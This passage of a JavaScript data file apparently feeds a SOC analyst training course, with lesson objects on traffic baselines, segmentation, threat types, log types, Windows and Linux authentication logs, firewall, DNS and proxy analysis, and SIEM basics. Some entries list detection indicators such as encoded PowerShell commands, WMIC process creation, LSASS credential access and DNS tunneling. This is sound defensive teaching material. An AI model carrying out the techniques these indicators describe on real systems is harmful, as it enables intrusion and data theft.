      definition: "Finance workstation connecting to banking sites during business hours? Normal. Same workstation uploading 5GB to cloud storage at 2 AM? That's your alert. Baselines reveal the anomalies attackers can't hide.",
      keyPoints: [
        "Time: Business hours normal; 2 AM = suspicious",
        "Volume: Baseline data transfer; spikes = exfiltration?",
        "Destination: Known vs unknown, expected vs unexpected",
        "Frequency: Beaconing patterns (regular callbacks)",
        "Direction: Servers don't initiate outbound connections"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Traffic Baseline Analysis',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  WORKSTATION-015 TRAFFIC PROFILE                           │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  Baseline (30-day avg)   │ Today                           │',
          '│  ─────────────────────────────────────────────────────────  │',
          '│  Data out: 50 MB/day     │ Data out: 4.8 GB 🔴             │',
          '│  Peak hours: 9AM-6PM     │ Activity: 2:15 AM 🔴            │',
          '│  Top dest: Office 365    │ Top dest: unknown.ru 🔴         │',
          '│  DNS queries: 500/day    │ DNS queries: 12,000 🔴          │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  ⚠️ ANOMALY SCORE: 94/100 - Multiple baseline violations   │',
          '│  🎯 Recommended: Investigate for data exfiltration         │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "UEBA alert: WORKSTATION-015 transferred 4.8GB outbound at 2:15 AM. Normal baseline is 50MB during business hours. Destination is cloud storage in Russia. This is textbook data exfiltration—act now.",
      whyItMatters: "Attackers can't avoid creating anomalies. Legitimate users have predictable patterns. Deviations from baseline are your detection opportunity—if you know what normal looks like.",
      frameworks: [
        { name: "NIST CSF", reference: "DE.AE-1 - Baseline Network Operations" },
        { name: "MITRE ATT&CK", reference: "TA0010 - Exfiltration" }
      ],
      domainIntegration: {
        soc: "UEBA tools automate baseline and anomaly detection",
        dataSecurity: "DLP correlates with traffic volume anomalies",
        ai: "ML essential for baseline learning and anomaly scoring"
      },
      operationalContext: {
        shiftRelevance: "Anomaly-based alerts are daily occurrence",
        analystAction: "Review baseline → Identify deviation → Assess context → Investigate",
        escalationTrigger: "High-confidence anomaly on critical asset"
      }
    },
    {
      topic: "Network segmentation basics",
      definition: "Segmentation is your ally. When an endpoint is compromised, good segmentation means the attacker can't reach the database server directly. That forced path gives you more detection opportunities.",
      keyPoints: [
        "VLANs: Virtual separation at network layer",
        "Firewall rules: Control traffic between segments",
        "Micro-segmentation: Zero Trust at workload level",
        "Blast radius: Segmentation limits spread",
        "Detection: Forced paths create monitoring points"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Segmentation Impact on Attacks',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  ATTACK PATH COMPARISON                                    │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  ❌ FLAT NETWORK (No segmentation)                          │',
          '│  Workstation ────────────────────────→ Database            │',
          '│              Direct access, no visibility                  │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  ✓ SEGMENTED NETWORK                                       │',
          '│  Workstation ─→ [FW Log] ─→ App ─→ [FW Log] ─→ Database   │',
          '│              Each hop = detection opportunity              │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  🎯 Segmentation forces attackers through monitored paths  │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Ransomware compromises workstation in user segment. With proper segmentation, it can't directly access the backup server in the management segment. The forced path through the firewall gives you logs and time to detect and contain.",
      whyItMatters: "Segmentation determines investigation scope. If a workstation is compromised, your first question: what segments can it reach? What's the blast radius?",
      frameworks: [
        { name: "NIST CSF", reference: "PR.AC-5 - Network Integrity" },
        { name: "Zero Trust", reference: "Core micro-segmentation principle" },
        { name: "PCI-DSS", reference: "Requirement 1 - Network Segmentation" }
      ],
      domainIntegration: {
        soc: "Firewall between segments provides detection logs",
        grc: "Segmentation required for PCI-DSS scope reduction",
        dataSecurity: "Sensitive data in isolated segments"
      },
      operationalContext: {
        shiftRelevance: "Segmentation context needed for blast radius assessment",
        analystAction: "Identify compromised segment → Map accessible targets → Contain if needed",
        escalationTrigger: "Lateral movement crossing segment boundaries"
      }
    }
  ],

  // Module 4: Core Security Fundamentals
  4: [
    {
      topic: "Threat, vulnerability, and risk defined",
      definition: "These three concepts form the foundation of security thinking. A threat is a potential attacker or event, a vulnerability is a weakness that could be exploited, and risk is the likelihood and impact of a threat exploiting a vulnerability.",
      keyPoints: [
        "Threat: Who/what could cause harm (hackers, malware, disasters)",
        "Vulnerability: Weakness that could be exploited (unpatched software, weak passwords)",
        "Risk = Threat × Vulnerability × Impact",
        "Risk assessment guides security priorities",
        "Residual risk: What remains after controls are applied"
      ],
      visualExample: {
        type: 'diagram',
        title: 'Risk Equation',
        items: ['Threat (Ransomware gang targeting healthcare)', '  × Vulnerability (Unpatched VPN server)', '  × Impact (Patient data encrypted, operations halt)', '  = HIGH RISK requiring immediate action']
      },
      realWorldExample: "A hospital has an unpatched VPN server (vulnerability). Ransomware groups actively target healthcare (threat). Patient data and operations would be severely impacted (impact). This combination = critical risk requiring urgent patching.",
      whyItMatters: "SOC alert prioritization is essentially risk assessment. You're constantly evaluating: How likely is this threat? How vulnerable are we? What's the potential impact?"
    },
    {
      topic: "The CIA Triad explained",
      definition: "The CIA Triad—Confidentiality, Integrity, and Availability—represents the three core goals of information security. Every security control, incident, and risk can be analyzed through this lens.",
      keyPoints: [
        "Confidentiality: Only authorized users can access data",
        "Integrity: Data is accurate and hasn't been tampered with",
        "Availability: Systems and data are accessible when needed",
        "Different attacks target different CIA elements",
        "Security controls aim to protect all three"
      ],
      visualExample: {
        type: 'list',
        title: 'CIA Triad in Action',
        items: ['Confidentiality Attack: Data breach exposing customer records', 'Integrity Attack: Attacker modifies financial records', 'Availability Attack: DDoS takes website offline', 'Ransomware: Attacks all three (encrypts data, denies access)']
      },
      realWorldExample: "A ransomware attack compromises confidentiality (attacker sees data), integrity (encrypts/modifies files), and availability (systems unusable). This is why ransomware is so damaging—it hits all three.",
      whyItMatters: "When assessing an incident, CIA helps you communicate impact: 'This breach affects confidentiality of 10,000 customer records' is clearer than 'data was accessed.'"
    },
    {
      topic: "Attack surfaces and vectors",
      definition: "An attack surface is the total of all possible entry points an attacker could use. Attack vectors are the specific paths used to breach security. Reducing attack surface reduces opportunity for attackers.",
      keyPoints: [
        "Attack surface: All exposed systems, services, and interfaces",
        "External surface: Internet-facing systems, public IPs",
        "Internal surface: Employee access, lateral movement paths",
        "Attack vector: Specific method used (phishing, exploit, credentials)",
        "Zero-day: Unknown vulnerability being exploited"
      ],
      visualExample: {
        type: 'list',
        title: 'Common Attack Vectors',
        items: ['📧 Phishing email with malicious attachment', '🔓 Stolen or weak credentials', '💻 Unpatched software vulnerability', '🔌 USB device with malware', '👤 Social engineering of employee', '🌐 Exposed API or misconfigured cloud service']
      },
      realWorldExample: "Company has VPN, email, and public website exposed to internet (attack surface). Attacker sends phishing email (vector) to employee, who enters credentials on fake page. Attacker now has VPN access.",
      whyItMatters: "When investigating an incident, you need to identify the attack vector: How did they get in? Understanding attack surfaces helps you assess exposure and recommend hardening."
    },
    {
      topic: "Security controls overview",
      definition: "Security controls are safeguards implemented to protect assets and reduce risk. They can be technical (firewalls), administrative (policies), or physical (door locks). Controls can prevent, detect, or respond to threats.",
      keyPoints: [
        "Preventive: Stop attacks before they succeed (firewalls, MFA)",
        "Detective: Identify attacks in progress or after (SIEM, IDS)",
        "Corrective: Fix damage after attack (backups, incident response)",
        "Technical, Administrative, Physical categories",
        "Defense in depth: Multiple layers of controls"
      ],
      visualExample: {
        type: 'diagram',
        title: 'Defense in Depth',
        items: ['Physical: Building security, server room locks', '  ↓', 'Network: Firewalls, segmentation, IDS', '  ↓', 'Endpoint: Antivirus, EDR, host firewall', '  ↓', 'Application: Input validation, authentication', '  ↓', 'Data: Encryption, access controls, DLP']
      },
      realWorldExample: "A phishing email bypasses email filter (preventive control failed). EDR detects malware execution (detective control works). SOC isolates workstation and removes malware (corrective control). Multiple layers provide backup.",
      whyItMatters: "SOC is a detective control—you detect threats. Understanding the control landscape helps you know what other controls exist, why an attack succeeded, and what mitigations to recommend."
    },
    {
      topic: "Introduction to Zero Trust",
      definition: "Zero Trust is a security model based on 'never trust, always verify.' Unlike traditional perimeter security, Zero Trust assumes breaches will occur and verifies every access request regardless of location.",
      keyPoints: [
        "No implicit trust based on network location",
        "Verify explicitly: Authenticate and authorize every request",
        "Least privilege: Minimum access needed for the task",
        "Assume breach: Design systems expecting compromise",
        "Continuous verification: Not just at login"
      ],
      visualExample: {
        type: 'comparison',
        title: 'Traditional vs Zero Trust',
        items: ['Traditional: "Inside network = trusted"', 'Zero Trust: "Verify every request, everywhere"', 'Traditional: VPN grants full network access', 'Zero Trust: Access only specific apps you need', 'Traditional: Perimeter firewall is key defense', 'Zero Trust: Identity is the new perimeter']
      },
      realWorldExample: "In Zero Trust, an employee working from home doesn't get full network access via VPN. They authenticate to access specific applications, and access is re-verified throughout the session based on behavior.",
      whyItMatters: "Zero Trust means more identity-based alerts and continuous verification. SOC sees more auth events to analyze, but also catches anomalies faster because every access is logged and verified."
    }
  ],

  // Module 5: Threat Landscape
  5: [
    {
      topic: "Malware types and behaviors",
      definition: "Malware is malicious software designed to damage, disrupt, or gain unauthorized access to systems. Different malware types have distinct behaviors and indicators that SOC analysts must recognize.",
      keyPoints: [
        "Virus: Self-replicating, attaches to files",
        "Worm: Self-propagating across networks",
        "Trojan: Disguised as legitimate software",
        "Ransomware: Encrypts files, demands payment",
        "Spyware: Steals information silently",
        "RAT: Remote Access Trojan for persistent control"
      ],
      visualExample: {
        type: 'list',
        title: 'Malware Behavioral Indicators',
        items: ['🔴 Ransomware: Mass file modification, ransom note creation', '🟠 Trojan: Beaconing to C2 server, unusual process spawning', '🟡 Worm: Rapid network scanning, SMB traffic spike', '⚫ RAT: Reverse shell connections, keylogging activity']
      },
      realWorldExample: "EDR alerts on suspicious PowerShell spawned from Word.exe. Investigation reveals it downloaded and executed a payload that's now beaconing to an external IP every 60 seconds—classic RAT behavior.",
      whyItMatters: "Recognizing malware types and behaviors helps you classify alerts accurately. A worm spreading laterally needs faster network containment than a contained endpoint infection."
    },
    {
      topic: "Phishing and social engineering",
      definition: "Phishing uses deceptive communications (email, SMS, calls) to trick users into revealing credentials, installing malware, or taking harmful actions. It exploits human psychology rather than technical vulnerabilities.",
      keyPoints: [
        "Phishing: Mass emails targeting many users",
        "Spear phishing: Targeted at specific individuals",
        "Whaling: Targeting executives",
        "Vishing: Voice-based social engineering",
        "Pretexting: Creating false scenarios to manipulate"
      ],
      visualExample: {
        type: 'list',
        title: 'Phishing Red Flags',
        items: ['⚠️ Sender domain slightly misspelled (g00gle.com)', '⚠️ Urgency and threats ("Account suspended in 24 hours")', '⚠️ Generic greeting ("Dear Customer")', '⚠️ Links that don\'t match displayed text', '⚠️ Unexpected attachments (Invoice.pdf.exe)', '⚠️ Requests for credentials or sensitive data']
      },
      realWorldExample: "CFO receives email appearing to be from CEO requesting urgent wire transfer. Domain is company-name-inc.com instead of company-name.com. Without verification, $500K is transferred to attacker.",
      whyItMatters: "Phishing is the #1 initial access vector. SOC analysts review phishing reports, analyze suspicious emails, and investigate when users click malicious links. You'll see this daily."
    },
    {
      topic: "Credential theft and abuse",
      definition: "Credential theft involves stealing usernames and passwords through various methods. Stolen credentials provide attackers with legitimate access, making detection challenging because activities appear authorized.",
      keyPoints: [
        "Credential stuffing: Using leaked credentials on other sites",
        "Password spraying: Common passwords against many accounts",
        "Keylogging: Capturing keystrokes",
        "Pass-the-hash: Using password hashes without cracking",
        "Golden ticket: Forged Kerberos tickets for unlimited access"
      ],
      visualExample: {
        type: 'flow',
        title: 'Credential Attack Chain',
        items: ['Phishing steals credentials → Attacker logs in via VPN → Uses valid credentials to access systems → Dumps more credentials → Moves laterally → Reaches domain admin']
      },
      realWorldExample: "User credentials from a 2019 LinkedIn breach are used to log into company VPN (credential stuffing). Attacker's IP is in Russia, user is in Mumbai. Geographic anomaly alert triggers SOC investigation.",
      whyItMatters: "Credential attacks bypass many technical controls. SOC detects them through behavioral anomalies—impossible travel, unusual access patterns, privilege escalation attempts."
    },
    {
      topic: "Insider threats",
      definition: "Insider threats come from people within the organization who have legitimate access but misuse it—intentionally (malicious insider) or unintentionally (negligent insider). They're difficult to detect because access appears authorized.",
      keyPoints: [
        "Malicious insider: Intentional data theft or sabotage",
        "Negligent insider: Accidental policy violations",
        "Compromised insider: Account taken over by external attacker",
        "Indicators: Unusual data access, after-hours activity, bulk downloads",
        "Requires behavior baselining to detect"
      ],
      visualExample: {
        type: 'list',
        title: 'Insider Threat Indicators',
        items: ['📥 Bulk download of files before resignation', '🕐 Accessing systems at unusual hours', '📧 Emailing sensitive data to personal account', '🔓 Accessing files outside job responsibilities', '📱 Copying data to unauthorized USB device']
      },
      realWorldExample: "Employee gives two-week notice. Over the next week, DLP alerts show them downloading 500 customer records and 50 product design files—significantly more than their normal pattern. Potential data theft before departure.",
      whyItMatters: "Insider threats require different detection approaches—you're looking for authorized users behaving abnormally. This is where identity risk scoring and behavioral analytics become essential."
    },
    {
      topic: "Attack motivations and actors",
      definition: "Understanding who attacks and why helps predict tactics and prioritize defense. Different threat actors have different goals, resources, and methods—from script kiddies to nation-states.",
      keyPoints: [
        "Nation-state: Espionage, sabotage, massive resources",
        "Cybercriminals: Financial gain, ransomware, theft",
        "Hacktivists: Political/social causes, defacement, leaks",
        "Script kiddies: Opportunistic, using available tools",
        "Insider: Personal gain, revenge, ideological"
      ],
      visualExample: {
        type: 'list',
        title: 'Threat Actor Profiles',
        items: ['🏛️ Nation-state: APT, long dwell time, targeted, stealthy', '💰 Cybercriminal: Quick monetization, ransomware, BEC fraud', '📢 Hacktivist: Public disruption, defacement, leaks', '🎮 Script kiddie: Known exploits, noisy, opportunistic']
      },
      realWorldExample: "Healthcare organization sees sophisticated, targeted attack with custom malware and months of persistence—likely nation-state. Contrast with opportunistic ransomware from known criminal group hitting unpatched VPN.",
      whyItMatters: "Threat actor identification influences response. A nation-state APT requires different handling than commodity malware—longer investigation, different containment, potential government notification."
    }
  ],

  // Module 6: Logs & Evidence
  6: [
    {
      topic: "What is a log?",
      definition: "A log is a record of events that occur in systems, applications, or networks. Each log entry typically contains a timestamp, source, event type, and relevant details. Logs are the primary evidence source for security investigations.",
      keyPoints: [
        "Logs record what happened, when, and to what/whom",
        "Generated by operating systems, applications, network devices",
        "Structured (JSON, CEF) or unstructured (text)",
        "Timestamped for chronological analysis",
        "Immutable when properly stored (evidence integrity)"
      ],
      visualExample: {
        type: 'diagram',
        title: 'Anatomy of a Log Entry',
        items: ['2024-01-15 10:23:45 | INFO | auth-server | LOGIN_SUCCESS', '     ↓              ↓         ↓              ↓', '  Timestamp      Severity   Source       Event Type', '', 'user=john.doe src_ip=10.0.1.22 method=password mfa=true']
      },
      realWorldExample: "When investigating a potential breach, you review login logs to see: 'Did this user actually log in? From where? At what time? Did MFA succeed?' Logs answer these questions with evidence.",
      whyItMatters: "Logs are your primary evidence. Without logs, you're guessing. Every investigation, every alert triage, every incident response relies on reading and interpreting logs."
    },
    {
      topic: "Types of logs (system, application, security)",
      definition: "Different sources generate different types of logs. System logs record OS events, application logs record software activity, and security logs specifically track security-relevant events like authentication and access.",
      keyPoints: [
        "System logs: OS events, hardware, drivers, boot/shutdown",
        "Application logs: Software-specific events, errors, actions",
        "Security logs: Authentication, authorization, policy violations",
        "Network logs: Firewall, DNS, proxy, flow data",
        "Audit logs: Compliance-specific event recording"
      ],
      visualExample: {
        type: 'list',
        title: 'Log Types & Examples',
        items: ['🖥️ System: Windows Event Log, Linux syslog, kernel messages', '📱 Application: Web server logs, database logs, custom app logs', '🔐 Security: Auth logs, access control events, security alerts', '🌐 Network: Firewall, IDS/IPS, DNS queries, proxy logs', '📋 Audit: File access tracking, privilege usage, compliance events']
      },
      realWorldExample: "Investigating data exfiltration requires multiple log types: security logs show who logged in, application logs show what database queries ran, network logs show large data transfer to external IP.",
      whyItMatters: "Different investigations need different log types. A malware investigation emphasizes endpoint/security logs; data theft investigation emphasizes database/network logs. Know what to look for where."
    },
    {
      topic: "Events vs alerts vs incidents",
      definition: "Events are raw log entries, alerts are events that match detection rules, and incidents are confirmed security issues requiring response. Understanding this hierarchy is essential for SOC workflow.",
      keyPoints: [
        "Event: Any logged occurrence (millions per day)",
        "Alert: Event matching detection rule (hundreds per day)",
        "Incident: Confirmed threat requiring response (few per day)",
        "Triage: Process of deciding if alert is incident",
        "False positive: Alert that isn't actually a threat"
      ],
      visualExample: {
        type: 'flow',
        title: 'Event to Incident Pipeline',
        items: ['1 million events/day → SIEM ingestion & correlation', '→ 500 alerts triggered by detection rules', '→ L1 triage: 450 false positives closed', '→ 50 alerts investigated by L2', '→ 5 confirmed incidents requiring response']
      },
      realWorldExample: "SIEM sees 50 failed logins (events). Detection rule triggers alert for 10+ failures from single IP. L1 analyst investigates—confirms it's a brute force attack against valid accounts (incident declared).",
      whyItMatters: "Your primary job as L1 is triage: converting alerts to either closed false positives or escalated incidents. Understanding this pipeline shows where you fit in the security workflow."
    },
    {
      topic: "Log as evidence",
      definition: "Logs serve as digital evidence for security investigations and legal proceedings. Proper handling ensures logs are admissible and trustworthy—they prove what happened and when.",
      keyPoints: [
        "Integrity: Logs must not be tampered with",
        "Chain of custody: Document who accessed logs when",
        "Timestamps: Must be accurate and synchronized (NTP)",
        "Centralized storage: Prevents local tampering",
        "Hashing: Proves logs haven't been modified"
      ],
      visualExample: {
        type: 'list',
        title: 'Evidence Handling Principles',
        items: ['✓ Collect logs immediately (prevent overwrite)', '✓ Create hash of log files (integrity proof)', '✓ Document collection process (chain of custody)', '✓ Store in tamper-evident location', '✓ Never analyze original—work on copies']
      },
      realWorldExample: "During breach investigation, attacker deleted local logs to cover tracks. However, logs were already forwarded to central SIEM with tamper-evident storage, preserving the evidence needed for forensics and prosecution.",
      whyItMatters: "If an incident leads to legal action, your logs become evidence. Following evidence handling principles ensures your work supports prosecution and protects the organization."
    },
    {
      topic: "Log retention and compliance",
      definition: "Log retention policies define how long logs must be kept. These are driven by both operational needs (investigations) and regulatory requirements (compliance mandates).",
      keyPoints: [
        "Regulatory requirements vary by industry and geography",
        "CERT-In: Security logs for 180 days rolling",
        "PCI-DSS: Audit trails for 1 year, 3 months immediate access",
        "Operational need: How far back could you need to investigate?",
        "Storage costs vs compliance/investigation needs"
      ],
      visualExample: {
        type: 'list',
        title: 'Common Retention Requirements',
        items: ['🇮🇳 CERT-In: Security logs 180 days minimum', '💳 PCI-DSS: 1 year, 3 months online', '🏦 RBI Guidelines: 5 years for financial records', '🔒 General best practice: 1 year hot, 7 years archive', '⚠️ Breach: Preserve affected logs indefinitely during investigation']
      },
      realWorldExample: "Breach discovered that started 8 months ago. If logs only retained for 6 months, critical early evidence is lost. Proper retention would have preserved the initial compromise logs.",
      whyItMatters: "During compliance audits, you must produce logs from specified periods. During investigations, you need logs from when the attack started—often weeks or months before detection."
    }
  ],

  // Modules 7-19 continuing with same depth...
  7: [
    {
      topic: "Windows Event Log structure",
      definition: "Windows Event Logs are the primary source of security telemetry on Windows systems. They're organized into channels (Security, System, Application) with each event having a unique ID, timestamp, and detailed properties.",
      keyPoints: [
        "Channels: Security, System, Application, PowerShell, etc.",
        "Event IDs: Unique numbers identifying event types",
        "Key Security IDs: 4624 (login), 4625 (failed), 4688 (process)",
        "Event Viewer: Native Windows tool for viewing logs",
        "XML structure with rich detail in event data"
      ],
      visualExample: {
        type: 'list',
        title: 'Critical Windows Event IDs',
        items: ['4624: Successful login (check logon type!)', '4625: Failed login attempt', '4648: Explicit credential logon', '4672: Admin privileges assigned', '4688: New process created', '4698/4699: Scheduled task created/deleted']
      },
      realWorldExample: "Alert triggers for Event ID 4625 (failed login) occurring 50 times in 1 minute from single IP. Quick check of 4624 events shows no successful logins—blocked brute force attack.",
      whyItMatters: "Windows dominates enterprise environments. Knowing key Event IDs lets you quickly interpret alerts without looking up documentation every time."
    },
    {
      topic: "Linux authentication logs",
      definition: "Linux systems log authentication events to text-based log files, primarily /var/log/auth.log (Debian/Ubuntu) or /var/log/secure (RHEL/CentOS). These logs capture SSH logins, sudo usage, and authentication failures.",
      keyPoints: [
        "/var/log/auth.log or /var/log/secure",
        "Plain text format, searchable with grep",
        "SSH: 'Accepted' vs 'Failed password' entries",
        "Sudo: 'session opened' with user context",
        "PAM: Pluggable Authentication Modules messages"
      ],
      visualExample: {
        type: 'diagram',
        title: 'Linux Auth Log Entry',
        items: ['Jan 15 10:23:45 server01 sshd[1234]: Failed password for admin from 192.168.1.50 port 22 ssh2', '    ↓          ↓           ↓               ↓                    ↓', 'Timestamp   Hostname    Service      Event Type             Source IP']
      },
      realWorldExample: "Grep auth.log for 'Failed password' and count occurrences by IP. IP 10.0.1.100 has 500 failures in 1 hour against root account—clear brute force attempt requiring investigation.",
      whyItMatters: "Linux servers often run critical applications. Being able to quickly parse auth logs to identify compromise attempts or successful unauthorized access is essential."
    },
    {
      topic: "Login success and failure patterns",
      definition: "Authentication patterns reveal security issues. Normal patterns have predictable timing and sources; anomalies like unusual times, locations, or high failure rates indicate potential attacks or compromised credentials.",
      keyPoints: [
        "Brute force: Many failures, same account, short time",
        "Password spray: Few failures per account, many accounts",
        "Credential stuffing: Valid credentials from unusual location",
        "Impossible travel: Logins from distant locations close in time",
        "Success after failures: May indicate successful brute force"
      ],
      visualExample: {
        type: 'list',
        title: 'Login Pattern Analysis',
        items: ['⚠️ 100 failures/minute → Brute force attack', '⚠️ 1-2 failures on 100 accounts → Password spraying', '⚠️ Login from India then USA in 30 min → Impossible travel', '⚠️ First login at 3 AM on weekend → Unusual time', '✓ Normal: Business hours, expected location, consistent device']
      },
      realWorldExample: "User account shows login from Mumbai at 9 AM, then login from London at 9:30 AM. Physically impossible—either VPN, or one session is attacker. Correlate with other activity to determine which.",
      whyItMatters: "Authentication anomalies are often the first indicator of credential compromise. Pattern recognition skills help you quickly identify attacks versus normal behavior variations."
    },
    {
      topic: "Privilege misuse detection",
      definition: "Privilege misuse occurs when users access systems or data beyond their normal needs. This could be malicious (insider threat) or indicate a compromised account being used for lateral movement.",
      keyPoints: [
        "Baseline normal behavior for comparison",
        "Privilege escalation: Gaining higher access",
        "Lateral movement: Using privileges to reach other systems",
        "Excessive access: Viewing/downloading more than needed",
        "Off-hours activity with privileged accounts"
      ],
      visualExample: {
        type: 'list',
        title: 'Privilege Abuse Indicators',
        items: ['🔴 Service account used for interactive login', '🔴 Admin account browsing HR files', '🟠 Bulk data access outside job role', '🟠 Privilege used during vacation', '🟡 Same admin credentials from multiple systems']
      },
      realWorldExample: "Service account (svc_backup) normally runs backup jobs. Alert shows it being used for interactive RDP login at 2 AM. Service accounts don't need interactive access—investigate for potential compromise.",
      whyItMatters: "Attackers aim for high privileges. Detecting privilege misuse catches both compromised accounts and insider threats. This is where identity analytics becomes critical."
    },
    {
      topic: "Suspicious activity indicators",
      definition: "Suspicious activity indicators are behavioral patterns that deviate from normal operations. In OS logs, these include unusual processes, command-line activity, service changes, and access to sensitive areas.",
      keyPoints: [
        "Unexpected process execution (especially from temp folders)",
        "Command-line indicators (encoded commands, download cradles)",
        "New services or scheduled tasks",
        "Registry modifications (persistence)",
        "Access to credential stores (SAM, LSASS)"
      ],
      visualExample: {
        type: 'list',
        title: 'Suspicious OS Activity',
        items: ['🔴 powershell.exe -enc [base64 encoded command]', '🔴 wmic process call create spawning from Office', '🟠 New service installed by non-admin user', '🟠 Scheduled task running scripts from %TEMP%', '🟡 Net commands enumerating domain users/groups']
      },
      realWorldExample: "Word.exe spawns cmd.exe which runs 'powershell -enc [base64]'. Decoding reveals it downloads and executes payload from external URL—classic macro-based malware delivery chain.",
      whyItMatters: "These indicators appear in EDR alerts and SIEM correlations. Recognizing the patterns helps you quickly assess alert severity and understand attack progression."
    }
  ],

  // Module 8-19 abbreviated for space - would continue with same detail
  8: [
    {
      topic: "Firewall log analysis",
      definition: "Firewall logs record all traffic decisions—allowed and blocked connections. They show source/destination IPs, ports, protocols, and actions, providing visibility into network activity and attack attempts.",
      keyPoints: [
        "Allow/Deny actions with source, destination, port",
        "Inbound vs outbound traffic direction",
        "High volume—focus on denied traffic and anomalies",
        "Connection patterns reveal attack attempts",
        "Correlate with threat intelligence for known bad IPs"
      ],
      visualExample: {
        type: 'list',
        title: 'Firewall Log Priorities',
        items: ['🔴 Outbound to known malicious IP → Compromised host', '🔴 Inbound attempts to sensitive ports → Attack recon', '🟠 Unusual outbound port usage → Possible C2', '🟡 Large data volume outbound → Potential exfil', '✓ Denied traffic = firewall doing its job']
      },
      realWorldExample: "Firewall logs show internal IP making repeated connections to external IP on port 443. Threat intel shows that IP is known C2 server. The internal host is likely compromised.",
      whyItMatters: "Firewall logs are high-volume but high-value. They often provide the first indication of compromise (C2 traffic) or attack attempts (inbound scanning)."
    },
    {
      topic: "DNS query logs",
      definition: "DNS logs record every domain name lookup. Since almost all network activity involves DNS, these logs provide visibility into what systems are communicating with—including command & control and data exfiltration.",
      keyPoints: [
        "Every connection usually starts with DNS query",
        "Query volume, frequency, and patterns matter",
        "DGA: Domain Generation Algorithm creates random domains",
        "DNS tunneling: Data hidden in DNS queries/responses",
        "Threat intel: Match queries against known bad domains"
      ],
      visualExample: {
        type: 'list',
        title: 'Suspicious DNS Patterns',
        items: ['🔴 Queries to known malicious domains', '🔴 Extremely long subdomain strings → Tunneling', '🔴 Random-looking domain names → DGA', '🟠 High query volume to single domain', '🟠 Queries to recently registered domains']
      },
      realWorldExample: "Workstation querying 'a3f8k2.attacker-domain.com' every 30 seconds. Long, random subdomain = data encoded in DNS queries. Classic DNS tunneling for data exfiltration.",
      whyItMatters: "DNS is often overlooked but incredibly valuable. Many advanced attacks use DNS for C2 because it's rarely blocked. Learning to spot anomalies in DNS logs catches threats others miss."
    },
    {
      topic: "Proxy and web logs",
      definition: "Proxy logs capture all web traffic details—URLs, user agents, request methods, response sizes. They provide visibility into exactly what users and applications are accessing on the internet.",
      keyPoints: [
        "Full URLs, not just domains",
        "User-agent strings identify browsers/applications",
        "HTTP methods: GET, POST (data upload)",
        "Response codes: 200 success, 404 not found, 500 error",
        "Content types and sizes"
      ],
      visualExample: {
        type: 'list',
        title: 'Suspicious Proxy Indicators',
        items: ['🔴 User-agent mismatch (malware default UA)', '🔴 POST to suspicious URL with large size', '🔴 Repeated requests to non-existent pages', '🟠 Unusual file downloads (.exe, .ps1)', '🟠 Traffic to IP addresses instead of domains']
      },
      realWorldExample: "Proxy shows repeated POST requests to pastebin-like site with 500KB bodies. User says they didn't do this. Likely automated exfiltration of company data—investigate endpoint immediately.",
      whyItMatters: "Proxy logs provide complete web activity visibility. When you need to understand exactly what was accessed or uploaded, proxy logs have the detail firewall logs lack."
    },
    {
      topic: "Lateral movement detection",
      definition: "Lateral movement is how attackers spread through a network after initial compromise. They use valid credentials and legitimate protocols, making detection challenging—but network patterns reveal the activity.",
      keyPoints: [
        "SMB (445): File sharing, often used for spreading",
        "RDP (3389): Remote desktop for interactive control",
        "WMI/WinRM: Remote Windows management",
        "PsExec: Admin tool often abused",
        "Pattern: Unusual admin connections between systems"
      ],
      visualExample: {
        type: 'flow',
        title: 'Lateral Movement Pattern',
        items: ['Compromised workstation → RDP to server → Dump creds → PsExec to domain controller → SMB to file server → All within same admin session']
      },
      realWorldExample: "Single user account connects via RDP to 15 different servers within 20 minutes. Normal for that user? No—they're in Finance. This is likely an attacker with stolen credentials moving laterally.",
      whyItMatters: "Lateral movement is the 'expand' phase of attacks. Catching it early limits damage. Network logs showing unusual internal connections are a key detection point."
    },
    {
      topic: "Data exfiltration indicators",
      definition: "Data exfiltration is the unauthorized transfer of data out of the organization. It's the attacker's goal in many breaches—detecting it requires monitoring for unusual outbound data patterns.",
      keyPoints: [
        "Volume anomalies: Large uploads or transfers",
        "Destination anomalies: Unknown or suspicious endpoints",
        "Time anomalies: Data transfers at unusual hours",
        "Protocol anomalies: HTTP/DNS for large data transfers",
        "Compression/encryption: Indicates intentional hiding"
      ],
      visualExample: {
        type: 'list',
        title: 'Exfiltration Red Flags',
        items: ['🔴 5GB upload to unknown cloud storage', '🔴 Large DNS TXT record requests (tunneling)', '🔴 Archive files sent to personal email', '🟠 FTP to external server at night', '🟠 Encrypted data to non-business destinations']
      },
      realWorldExample: "DLP alert: 3GB .7z file uploaded to personal Google Drive at 11 PM. User is in HR with access to employee records. Contains compressed database backup of employee personal data.",
      whyItMatters: "Data exfiltration is often the final step of a breach. Detecting it—even after data is taken—is critical for understanding scope, meeting disclosure requirements, and legal response."
    }
  ],

  // Continue with modules 9-19 with same depth
  9: [
    {
      topic: "What is a SIEM?",
      definition: "A SIEM (Security Information and Event Management) is a central platform that collects, normalizes, correlates, and analyzes security data from across the organization. It's the primary tool for SOC analysts.",
      keyPoints: [
        "Aggregates logs from all sources into one place",
        "Normalizes different log formats for analysis",
        "Correlation: Connects related events across sources",
        "Alerting: Rules detect suspicious patterns",
        "Search: Enables investigation and threat hunting"
      ],
      visualExample: {
        type: 'flow',
        title: 'SIEM Data Flow',
        items: ['Log Sources (firewall, endpoints, apps) → Collection & Parsing → Normalization → Storage → Correlation Rules → Alerts → Analyst Dashboard']
      },
      realWorldExample: "SIEM correlates: failed VPN login (auth log) + successful login 1 min later (auth log) + immediate access to sensitive files (file log) + large outbound transfer (network log) = potential breach alert.",
      whyItMatters: "The SIEM is your primary workspace. Understanding how it works helps you search effectively, trust its correlations, and know its limitations when investigating."
    },
    {
      topic: "Log ingestion and normalization",
      definition: "Ingestion is how logs enter the SIEM; normalization standardizes different log formats into common fields. This enables searching across sources using consistent field names.",
      keyPoints: [
